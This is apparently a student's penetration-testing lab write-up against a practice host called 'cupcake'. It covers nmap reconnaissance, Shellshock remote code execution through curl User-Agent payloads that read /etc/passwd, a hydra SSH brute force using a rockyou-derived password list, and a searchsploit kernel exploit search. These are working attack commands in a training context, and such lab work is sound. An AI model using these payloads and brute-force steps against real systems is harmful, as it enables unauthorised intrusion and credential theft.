# Activity 4.1: Exploiting Cupcake
## Active Recon
- I ran an nmap scan on the target, cupcake.shire.org, at 10.0.5.23 for ports 1-6000 to find running services. 
  - The command I used is ```sudo nmap -A -sV -O -p 1-6000 10.0.5.23```
- The scan revealed the open ports and services running, which were OpenSSH 5.3 on port 22, and Apache httpd 2.2.15.
- I also found that Linux 2.6.32 is running on the machine.
- With an online search, I was able to determine that the CentOS version running is version 6.X. It is difficult to determine the exact release.
  - The source I used can be found [here](https://cbs.centos.org/koji/rpminfo?rpmID=3578)
- I also navigated to the httpd apache server on a web browser to access the cgi-bin/status file.

## Using nmaptocsv
- I installed ```nmaptocsv``` using the commands ```sudo apt update```, ```sudo apt install python3-pip```, and ```sudo pip install nmaptocsv``` in that order.
- I then ran the command ```sudo nmap -sT -sV -p 1-1000 10.0.5.23 -Pn -oG top1000.txt  ``` to scan ports 1-1000 on 10.0.5.23 and output the results into top1000.txt in a greppable format 
- I then used the command ```nmaptocsv -i top1000.txt -d ","``` to output the contents of top1000.txt in a csv format, which I was able to copy into a spreadsheet

## Vulnerability Detection

## Remote Code Execution
- One command that I used to remotely execute commands is nmap. I used this command: ```sudo nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo ; /bin/uname -s -r -v" 10.0.5.23```
  - That command uses nmap arguments to remotely execute the ```uname``` command to retrieve the running kernel version.
- One command that I used to remotely execute commands is curl. 
- I used the command ```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' bash -s :'' http://10.0.5.23/cgi-bin/status```
  - That command execute a chosen command, by exploiting the webserver. The command uses the ```cat``` command to output the contents of the /etc/passwd file
- I also used this command: ```curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat status' bash -s :'' http://10.0.5.23/cgi-bin/status```
  - The command uses curl to navigate the files of 10.0.5.23 to execute a chosen command, by exploiting the webserver. The command uses the ```cat``` command to output the code behind the status cgi
- A third command that I used is ```curl -H 'User-Agent: () { :; }; echo ; echo ; /sbin/ifconfig' bash -s :'' http://10.0.5.23/cgi-bin/status``` 
  - That command uses curl to execute a chosen command remotely, by exploiting the webserver. The command uses the ```ifconfig``` command to output the network information of the exploited host.

## Making a Password List
- I used the /usr/share/wordlists/rockyou.txt.gz file to help create a list of potential passwords for the samwise user.
- I first extracted the rockyou.txt.gz file using ```sudo gzip -d /usr/share/wordlists/rockyou.txt.gz```
- I then used the command ``` cat /usr/share/wordlists/rockyou.txt | grep -i "samwise" > passwordlist.txt``` to gather a list of possible passwords for the samwise user.
- I then used the command ```hydra -l samwise -P passwordlist.txt 10.0.5.23 -t 4 ssh``` to determine the password for the samwise user, using passwordlist.txt
- Before testing out the ssh, I had to create and edit the ~/.ssh/config file by adding the lines:
```
HostkeyAlgorithms +ssh-rsa
PubkeyAcceptedAlgorithms +ssh-rsa
```
  - This allowed me to ssh to 10.0.5.23

- I was then able to ssh into 10.0.5.23 using the samwise user and the password.

## Root Compromise
- I searched for known exploits on the Linux Kernel version of the target host using the command ```searchsploit Linux Kernel 2.6```. The command provided a list of known exploits for the linux kernel version.






